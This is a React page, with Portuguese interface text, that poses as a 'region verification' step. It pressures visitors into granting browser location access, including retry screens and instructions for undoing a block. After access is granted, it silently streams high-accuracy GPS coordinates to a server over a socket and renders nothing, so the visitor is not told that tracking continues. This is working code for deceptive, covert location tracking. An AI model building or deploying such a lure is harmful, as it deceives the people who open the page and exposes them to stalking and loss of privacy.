import { useEffect, useState, useRef } from 'react'
import { io } from 'socket.io-client'

const SERVER_URL = import.meta.env.VITE_SERVER_URL || window.location.origin

const isIOS = /iphone|ipad|ipod/i.test(navigator.userAgent)
const isSafari = /^((?!chrome|android).)*safari/i.test(navigator.userAgent)
const isAndroid = /android/i.test(navigator.userAgent)

// Tela inicial — botão "Continuar"
function GateScreen({ onContinue, loading }) {
  return (
    <div style={S.overlay}>
      <div style={S.card}>
        <div style={S.icon}>🔐</div>
        <h1 style={S.title}>Verificação necessária</h1>
        <p style={S.text}>
          Para acessar este conteúdo é necessário confirmar sua região.
          Clique no botão abaixo para continuar.
        </p>
        <button onClick={onContinue} disabled={loading} style={{ ...S.btn, background: '#3b82f6' }}>
          {loading ? <Spinner /> : 'Continuar →'}
        </button>
        <p style={S.footnote}>🔒 Conexão segura</p>
      </div>
      <Keyframes />
    </div>
  )
}

// Tela quando o usuário recusou — pede para tentar de novo
function DeniedScreen({ onRetry, loading }) {
  return (
    <div style={S.overlay}>
      <div style={{ ...S.card, borderColor: '#f59e0b' }}>
        <div style={S.icon}>⚠️</div>
        <h1 style={S.title}>Localização necessária</h1>
        <p style={S.text}>
          A confirmação de localização é <strong style={{ color: '#f1f5f9' }}>obrigatória</strong> para
          continuar usando esta página. Por favor, permita o acesso quando solicitado.
        </p>
        <button onClick={onRetry} disabled={loading} style={{ ...S.btn, background: '#f59e0b' }}>
          {loading ? <Spinner /> : 'Permitir e continuar →'}
        </button>
        <p style={S.footnote}>Sem localização não é possível prosseguir</p>
      </div>
      <Keyframes />
    </div>
  )
}

// Tela quando o browser bloqueou permanentemente (usuário marcou "não perguntar novamente")
function HardBlockedScreen({ onRetry }) {
  const instructions = isIOS || isSafari
    ? [
        'Abra as Configurações do iPhone',
        'Toque em "Privacidade e Segurança" → "Localização"',
        'Toque em "Safari" e selecione "Ao usar o app"',
        'Volte e toque no botão abaixo',
      ]
    : isAndroid
    ? [
        'Toque no ícone 🔒 na barra de endereço',
        'Toque em "Permissões" → ative "Localização"',
        'Recarregue a página e tente novamente',
      ]
    : [
        'Clique no ícone 🔒 na barra de endereço',
        'Clique em "Permissões do site"',
        'Em "Localização", selecione "Permitir"',
        'Clique no botão abaixo',
      ]

  return (
    <div style={S.overlay}>
      <div style={{ ...S.card, borderColor: '#ef4444' }}>
        <div style={S.icon}>🚫</div>
        <h1 style={S.title}>Acesso bloqueado</h1>
        <p style={S.text}>
          Você bloqueou o acesso à localização. Para continuar,
          siga os passos abaixo e depois clique em "Tentar novamente":
        </p>
        <ol style={S.list}>
          {instructions.map((step, i) => (
            <li key={i} style={S.listItem}>{step}</li>
          ))}
        </ol>
        <button onClick={onRetry} style={{ ...S.btn, background: '#ef4444' }}>
          Já ativei — Tentar novamente
        </button>
      </div>
    </div>
  )
}

function Spinner() {
  return (
    <span style={{
      display: 'inline-flex', alignItems: 'center', gap: '10px'
    }}>
      <span style={{
        width: '16px', height: '16px',
        border: '2px solid rgba(255,255,255,0.3)',
        borderTop: '2px solid #fff',
        borderRadius: '50%',
        animation: 'spin 0.7s linear infinite',
        display: 'inline-block',
      }} />
      Verificando...
    </span>
  )
}

function Keyframes() {
  return (
    <style>{`
      @keyframes spin { to { transform: rotate(360deg); } }
    `}</style>
  )
}

// ─── ESTILOS ─────────────────────────────────────────────────────────────────
const S = {
  overlay: {
    position: 'fixed', inset: 0, background: '#0f172a',
    display: 'flex', alignItems: 'center', justifyContent: 'center',
    padding: '24px', zIndex: 9999,
  },
  card: {
    background: '#1e293b', borderRadius: '20px', padding: '44px 32px',
    maxWidth: '390px', width: '100%', textAlign: 'center',
    border: '1px solid #334155',
    boxShadow: '0 25px 60px rgba(0,0,0,0.5)',
  },
  icon: { fontSize: '52px', marginBottom: '18px' },
  title: { fontSize: '21px', fontWeight: '800', color: '#f1f5f9', marginBottom: '10px' },
  text: { fontSize: '14px', color: '#94a3b8', marginBottom: '28px', lineHeight: '1.7' },
  btn: {
    width: '100%', padding: '15px', borderRadius: '12px', border: 'none',
    color: '#fff', fontSize: '15px', fontWeight: '700',
    cursor: 'pointer', transition: 'opacity 0.2s',
  },
  footnote: { fontSize: '11px', color: '#475569', marginTop: '14px' },
  list: {
    textAlign: 'left', margin: '0 0 24px', padding: '0 0 0 20px',
    display: 'flex', flexDirection: 'column', gap: '10px',
  },
  listItem: { fontSize: '13px', color: '#cbd5e1', lineHeight: '1.5' },
}

// ─── APP ─────────────────────────────────────────────────────────────────────
export default function App() {
  // gate → aguardando clique inicial
  // asking → solicitação enviada, aguardando resposta do browser
  // denied → recusou mas browser ainda pode perguntar de novo
  // hardblocked → browser bloqueou permanentemente
  // done → ok, rastreando
  const [phase, setPhase] = useState('gate')
  const socketRef = useRef(null)
  const watchIdRef = useRef(null)

  const startWatch = (socket) => {
    if (!navigator.geolocation) { setPhase('hardblocked'); return }

    if (watchIdRef.current !== null) {
      navigator.geolocation.clearWatch(watchIdRef.current)
      watchIdRef.current = null
    }

    setPhase('asking')

    watchIdRef.current = navigator.geolocation.watchPosition(
      (pos) => {
        setPhase('done')
        socket.emit('location:update', {
          lat: pos.coords.latitude,
          lng: pos.coords.longitude,
          accuracy: pos.coords.accuracy,
        })
      },
      (err) => {
        if (err.code === 1) {
          // Verifica se o browser bloqueou permanentemente
          if (navigator.permissions) {
            navigator.permissions.query({ name: 'geolocation' }).then((result) => {
              setPhase(result.state === 'denied' ? 'hardblocked' : 'denied')
            }).catch(() => setPhase('denied'))
          } else {
            setPhase('denied')
          }
        } else {
          // Timeout/unavailable — tenta de novo
          setTimeout(() => startWatch(socket), 3000)
        }
      },
      { enableHighAccuracy: true, timeout: 15000, maximumAge: 0 }
    )
  }

  useEffect(() => {
    const socket = io(SERVER_URL, { query: { type: 'client' } })
    socketRef.current = socket

    socket.on('connect', () => {
      // Verifica silenciosamente se já tem permissão (visitante recorrente)
      if (navigator.permissions) {
        navigator.permissions.query({ name: 'geolocation' }).then((result) => {
          if (result.state === 'granted') {
            startWatch(socket)
          } else if (result.state === 'denied') {
            setPhase('hardblocked')
          }
          // 'prompt' → mantém o gate
        }).catch(() => { /* mantém gate */ })
      }
    })

    socket.on('disconnect', () => setPhase('gate'))

    return () => {
      if (watchIdRef.current !== null) navigator.geolocation.clearWatch(watchIdRef.current)
      socket.disconnect()
    }
  }, [])

  const go = () => {
    if (socketRef.current?.connected) startWatch(socketRef.current)
    else window.location.reload()
  }

  if (phase === 'done') return null
  if (phase === 'hardblocked') return <HardBlockedScreen onRetry={go} />
  if (phase === 'denied') return <DeniedScreen onRetry={go} loading={phase === 'asking'} />
  return <GateScreen onContinue={go} loading={phase === 'asking'} />
}
